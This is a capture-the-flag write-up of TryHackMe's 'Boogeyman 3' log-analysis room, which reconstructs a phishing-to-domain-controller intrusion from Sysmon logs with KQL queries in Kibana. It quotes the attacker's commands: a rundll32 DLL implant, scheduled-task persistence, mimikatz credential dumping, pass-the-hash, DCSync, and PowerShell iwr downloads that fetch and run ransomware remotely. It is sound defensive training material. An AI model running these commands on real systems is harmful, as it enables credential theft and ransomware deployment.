# Boogeyman 3 | TryHackMe Writeup

- **Author:** [n1cebot](https://github.com/n1cebot)
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **OS:** Windows
- **Room:** [Boogeyman 3](https://tryhackme.com/room/boogeyman3)
- **Category:** Log Analysis
- **Tools:** Kibana, Sysmon

## Scenario

> Due to the previous attacks of Boogeyman, Quick Logistics LLC hired a managed security service provider to handle its Security Operations Center. Little did they know, the Boogeyman was still lurking and waiting for the right moment to return.
>
> Without tripping any security defences of Quick Logistics LLC, the Boogeyman was able to compromise one of the employees and stayed in the dark, waiting for the right moment to continue the attack. Using this initial email access, the threat actors attempted to expand the impact by targeting the CEO, Evan Hutchinson.
>
> ![Phishing email sent to the CEO](images/phishing-email-to-ceo.png)
>
> The email appeared questionable, but Evan still opened the attachment despite the scepticism. After opening the attached document and seeing that nothing happened, Evan reported the phishing email to the security team.
>
> Upon receiving the phishing email report, the security team investigated the workstation of the CEO. During this activity, the team discovered the email attachment in the downloads folder of the victim.
>
> ![ISO attachment in the Downloads folder](images/iso-attachment-in-downloads.png)
>
> In addition, the security team also observed a file inside the ISO payload, as shown in the image below.
>
> ![File inside the mounted ISO](images/hta-file-inside-iso.png)
>
> Lastly, it was presumed by the security team that the incident occurred between **August 29 and August 30, 2023**.
>
> Given the initial findings, you are tasked to analyse and assess the impact of the compromise.

In this room I follow the attacker from a phishing attachment on the CEO's workstation, through a second workstation, up to the domain controller. Everything is done with KQL queries over Sysmon logs in Kibana.

## Questions

- **Q1.** What is the PID of the process that executed the initial stage 1 payload?
- **Q2.** The stage 1 payload attempted to implant a file to another location. What is the full command-line value of this execution?
- **Q3.** The implanted file was eventually used and executed by the stage 1 payload. What is the full command-line value of this execution?
- **Q4.** The stage 1 payload established a persistence mechanism. What is the name of the scheduled task created by the malicious script?
- **Q5.** The execution of the implanted file inside the machine has initiated a potential C2 connection. What is the IP and port used by this connection?
- **Q6.** The attacker has discovered that the current access is a local administrator. What is the name of the process used by the attacker to execute a UAC bypass?
- **Q7.** Having a high privilege machine access, the attacker attempted to dump the credentials inside the machine. What is the GitHub link used by the attacker to download a tool for credential dumping?
- **Q8.** After successfully dumping the credentials inside the machine, the attacker used the credentials to gain access to another machine. What is the username and hash of the new credential pair?
- **Q9.** Using the new credentials, the attacker attempted to enumerate accessible file shares. What is the name of the file accessed by the attacker from a remote share?
- **Q10.** After getting the contents of the remote file, the attacker used the new credentials to move laterally. What is the new set of credentials discovered by the attacker?
- **Q11.** What is the hostname of the attacker's lab machine for its lateral movement attempt?
- **Q12.** Using the malicious command executed by the attacker from the first machine to move laterally, what is the parent process name of the malicious command executed on the second compromised machine?
- **Q13.** The attacker then dumped the hashes in this second machine. What is the username and hash of the newly dumped credentials?
- **Q14.** After gaining access to the domain controller, the attacker attempted to dump the hashes via a DCSync attack. Aside from the administrator account, what account did the attacker dump?
- **Q15.** After dumping the hashes, the attacker attempted to download another remote file to execute ransomware. What is the link used by the attacker to download the ransomware binary?

## Initial Triage

All the logs were in Kibana, in the `winlogbeat-*` index. Based on the scenario I set the time range from Aug 29, 2023 00:00 to Aug 31, 2023 00:00, so both days were covered.

I started with a simple KQL query to find all Sysmon Event ID 1 (Process Creation) events that mention the stage 1 payload:

```
event.code:1 and "ProjectFinancialSummary_Q3"
```

![Kibana search for the stage 1 payload](images/kibana-stage1-payload-search.png)

It returned 4 events, so I started with the earliest one. It was `mshta.exe` running `D:\ProjectFinancialSummary_Q3.pdf.hta`, so the "PDF" was actually an HTA file and the ISO was mounted as `D:`. To get the PID I checked the `process.pid` field: `[REDACTED]` (Q1).

The other three hits were `xcopy.exe`, `rundll32.exe` and `powershell.exe`.

## Stage 1: Dropping and Running the Implant

To see everything the HTA started, I filtered for Event ID 1 events with the `mshta.exe` PID as the parent PID:

```
event.code:1 AND process.parent.pid:[REDACTED]
```

In the results I found the event related to the implanted file. `xcopy.exe` copied a file from the ISO into the user's Temp folder (`/h` makes it copy hidden files too):

```cmd
"C:\Windows\System32\xcopy.exe" /s /i /e /h D:\[REDACTED] C:\Users\EVAN~1.HUT\AppData\Local\Temp\[REDACTED]
```

![xcopy event details](images/xcopy-event-details.png)

`ParentProcessId` and `ParentImage` show it was started by the HTA, so the full command line of this execution is `[REDACTED]` (Q2).

Next I wanted to see how the copied file was used, so I added its name to the filter:

```
event.code:1 AND process.parent.pid:[REDACTED] AND process.command_line:*[REDACTED]*
```

This returned the execution of the implanted file with `rundll32.exe`:

```cmd
"C:\Windows\System32\rundll32.exe" D:\[REDACTED],DllRegisterServer
```

![rundll32 command line](images/rundll32-command-line.png)

So the implanted file is actually a DLL, and here it was run straight from the ISO. The full command line is `[REDACTED]` (Q3).

## Persistence

To find the scheduled task, I changed the filter to look for `ScheduledTask` in the command line:

```
event.code:1 AND process.parent.pid:[REDACTED] AND process.command_line:*ScheduledTask*
```

It returned only one event, a PowerShell command that builds and registers the task:

```powershell
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" $A = New-ScheduledTaskAction -Execute 'rundll32.exe' -Argument 'C:\Users\EVAN~1.HUT\AppData\Local\Temp\[REDACTED],DllRegisterServer'; $T = New-ScheduledTaskTrigger -Daily -At 06:00; $S = New-ScheduledTaskSettingsSet; $P = New-ScheduledTaskPrincipal $env:username; $D = New-ScheduledTask -Action $A -Trigger $T -Principal $P -Settings $S; Register-ScheduledTask [REDACTED] -InputObject $D -Force;
```

![Scheduled task command line](images/scheduled-task-command-line.png)

The task runs the copy of the DLL from Temp every day at 06:00. The name passed to `Register-ScheduledTask` is `[REDACTED]` (Q4).

## Command and Control

Since `rundll32.exe` was now running the implant, I looked for Sysmon Event ID 3 (Network Connection) events from that process:

```
event.code:3 AND process.name:rundll32.exe
```

![Network connections from rundll32.exe](images/rundll32-network-connections.png)

There were 14,211 hits, starting right after `rundll32.exe` ran the DLL. To check if they all went to the same place, I clicked the `destination.ip` and `destination.port` fields in the left sidebar. Each of them had only one value, at 100%: `[REDACTED]` (Q5).

## Discovery and UAC Bypass

Next I wanted to see what the attacker ran through the implant. I filtered for processes started by `rundll32.exe` and added `process.parent.name`, `process.name` and `process.command_line` as columns:

```
event.code:1 AND process.parent.name:rundll32.exe
```

![Child processes of rundll32.exe](images/rundll32-child-processes.png)

The first commands are discovery: `whoami /all`, `net users`, `net localgroup administrators` and `whoami /groups`, so that's where the attacker checked that the user is a local admin. Right after that there are two executions of a binary I wasn't sure about. After some quick research online I found that it's a Windows binary that runs elevated without a UAC prompt, and it can be abused through an `ms-settings` registry key in HKCU to run the attacker's command as admin. So this was the UAC bypass: `[REDACTED]` (Q6).

The last hit on the screenshot is from much later (01:40) and shows `Invoke-Command` to the second workstation with an encoded PowerShell command.

## Credential Access

With high privileges, the next step was credential dumping with a tool from GitHub. I searched for PowerShell processes with `github` in the command line:

```
event.code:1 AND process.name:powershell.exe AND process.command_line:*github*
```

![PowerShell downloads from GitHub](images/powershell-github-downloads.png)

I immediately noticed PowerShell downloading mimikatz (a popular credential dumping tool) with `iwr` and saving it as `mimi.zip`. The download link is `[REDACTED]` (Q7).

There were also events with `PowerView.ps1`, a PowerShell script for AD enumeration. The attacker loaded it straight into memory with `iex(iwr ...)` and ran `Get-DomainComputer`, `Get-Domain`, `Get-DomainUser` and later `Invoke-ShareFinder`.

Then I searched for mimikatz executions:

```
event.code:1 AND process.name:mimikatz.exe
```

![mimikatz executions](images/mimikatz-wkstn-0051.png)

The first two hits ran from `C:\Windows\Temp\m\`:

```cmd
"C:\Windows\Temp\m\x64\mimi\x64\mimikatz.exe" privilege::debug sekurlsa::logonpasswords exit
"C:\Windows\Temp\m\x64\mimi\x64\mimikatz.exe" "sekurlsa::pth /user:[REDACTED] /domain:QUICKLOGISTICS /ntlm:[REDACTED] /run:powershell.exe" exit
```

`sekurlsa::logonpasswords` dumps credentials from LSASS. Sysmon doesn't log the output, so I couldn't see what was dumped, but the next command shows what the attacker used. `sekurlsa::pth` (pass-the-hash) starts `powershell.exe` as another user using only their NTLM hash. That's the new credential pair: `[REDACTED]` (Q8).

## Share Enumeration and Lateral Movement

To find access to remote shares, I filtered for Event ID 1 events with UNC paths (`\\`) in the command line. In KQL the backslash has to be escaped, so each `\` becomes `\\`:

```
event.code:1 AND process.command_line:*\\\\*
```

![Commands with UNC paths](images/unc-path-commands.png)

```powershell
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "ls FileSystem::\\[REDACTED].quicklogistics.org\ITFiles"
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "cat FileSystem::\\[REDACTED].quicklogistics.org\ITFiles\[REDACTED]"
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "ls FileSystem::\\DC01.quicklogistics.org\c$"
```

The attacker listed the `ITFiles` share on another workstation and then read the file `[REDACTED]` (Q9) from it. The third hit was a listing of `C$` on `DC01` at 01:34:20.

Now I had the name of the second workstation, so I wrote a query for PowerShell executions on WKSTN-0051 with that hostname in the command line, to filter out everything else:

```
event.code:1 AND host.name:WKSTN-0051.quicklogistics.org AND process.name:powershell.exe AND process.command_line:*[REDACTED]*
```

![PowerShell commands targeting the second workstation](images/lateral-movement-credentials.png)

Besides the two share commands, there were two attempts at the same thing: building a `PSCredential` object from a plaintext password and running `Invoke-Command` on the second workstation:

```powershell
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "$credential = (New-Object PSCredential -ArgumentList ('QUICKLOGISTICS\[REDACTED]', (ConvertTo-SecureString '[REDACTED]' -AsPlainText -Force))) ; Invoke-Command -Credential $credential -ComputerName [REDACTED] -ScriptBlock {whoami}"
```

The logs don't show what was inside the script, but these credentials appear about 30 seconds after the file was read. The new set of credentials is `[REDACTED]` (Q10).

Although the question asks for the "attacker's lab machine", the logs show a lateral movement attempt from the initial foothold (WKSTN-0051) to an internal workstation. The attacker used `Invoke-Command` for remote execution, and the `-ComputerName` parameter points to `[REDACTED]` (Q11).

The command run remotely was `whoami`, so I filtered for `whoami.exe` executions on the second workstation:

```
event.code:1 AND host.hostname:[REDACTED] AND process.name:whoami.exe
```

It returned 2 events and I checked the first one because its time matched the `Invoke-Command` from WKSTN-0051. Its `process.parent.name` was `[REDACTED]` (Q12), which makes sense since `Invoke-Command` runs commands over WinRM.

## Second Workstation

Next I filtered for mimikatz executions on the second workstation:

```
event.code:1 AND host.hostname:[REDACTED] AND process.name:mimikatz.exe
```

![mimikatz on the second workstation](images/mimikatz-second-workstation.png)

Same thing as before: the attacker dumped credentials and less than a minute later started pass-the-hash as administrator with a new hash:

```cmd
"C:\Users\[REDACTED]\Documents\mimi\x64\mimikatz.exe" privilege::debug sekurlsa::logonpasswords exit
"C:\Users\[REDACTED]\Documents\mimi\x64\mimikatz.exe" "sekurlsa::pth /user:administrator /domain:QUICKLOGISTICS /ntlm:[REDACTED] /run:powershell.exe" exit
```

The newly dumped credentials are `[REDACTED]` (Q13). There was also an `lsadump::dcsync` for administrator run from this workstation at 01:35:15.

## Domain Controller

In the UNC results from before there was also `ls` on `C$` of DC01 at 01:34:20, a few minutes after the pass-the-hash as administrator, so that's probably how the attacker got to the DC.

Since I knew the attacker was using mimikatz, I filtered for `mimikatz.exe` on the domain controller (any hostname with `DC` in it):

```
event.code:1 AND host.hostname:*DC* AND process.name:mimikatz.exe
```

![DCSync on DC01](images/dcsync-on-dc01.png)

It returned 2 events on DC01, both `lsadump::dcsync`:

```cmd
"C:\Users\Administrator\Documents\mimi\x64\mimikatz.exe" "lsadump::dcsync /domain:quicklogistics.org /user:[REDACTED]" exit
"C:\Users\Administrator\Documents\mimi\x64\mimikatz.exe" "lsadump::dcsync /domain:quicklogistics.org /user:administrator" exit
```

DCSync asks the DC to replicate an account's password hash, the same way another DC would. Aside from administrator, the attacker dumped `[REDACTED]` (Q14).

For the ransomware download I searched for PowerShell commands with `iwr` on the DC:

```
event.code:1 AND host.hostname:*DC* AND process.name:powershell.exe AND process.command_line:*iwr*
```

![Ransomware download on DC01](images/ransomware-download-dc01.png)

Apart from another mimikatz download, at 01:53:13 the attacker downloaded the ransomware binary to DC01:

```powershell
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "iwr http://[REDACTED]/[REDACTED] -outfile [REDACTED]"
```

The link used to download the ransomware is `[REDACTED]` (Q15).

The next four commands push the same binary to both workstations with `Invoke-Command`. On the second workstation it's also run, on WKSTN-0051 it's only downloaded:

```powershell
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "Invoke-Command -ComputerName [REDACTED].quicklogistics.org -ScriptBlock {iwr http://[REDACTED]/[REDACTED] -outfile C:\Users\[REDACTED]\[REDACTED]; C:\Users\[REDACTED]\[REDACTED]}"
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "Invoke-Command -ComputerName WKSTN-0051.quicklogistics.org -ScriptBlock {iwr http://[REDACTED]/[REDACTED] -outfile C:\Users\evan.hutchinson\[REDACTED];}"
```

## Timeline

Times are taken from Kibana (UTC).

- **Aug 29, 23:51** - the HTA runs on the CEO's workstation (WKSTN-0051), the DLL is dropped and run, the scheduled task is created and C2 traffic starts.
- **23:53 - 23:54** - discovery and UAC bypass.
- **Aug 30, 00:06 - 00:14** - PowerView enumeration, mimikatz, pass-the-hash and `Invoke-ShareFinder`.
- **00:18 - 00:20** - script read from a share on the second workstation, then `Invoke-Command` with the credentials.
- **01:30 - 01:35** - mimikatz on the second workstation, pass-the-hash as administrator, `C$` on DC01 listed.
- **01:40** - encoded PowerShell sent to the second workstation.
- **01:46 - 01:48** - mimikatz and DCSync on DC01.
- **01:53 - 02:01** - ransomware downloaded on DC01 and pushed to both workstations.

## Lessons learned

- Filtering by `process.parent.pid` made it easy to see everything the HTA started.
- Sysmon only logs the command line, not the output, so with mimikatz I had to figure out what was dumped from what the attacker used next.
- In KQL backslashes need escaping, so searching for UNC paths needs `\\\\`.
- I'd add `host.name` as a column from the start. In a few queries I didn't have it, so it wasn't always clear which machine an event came from.
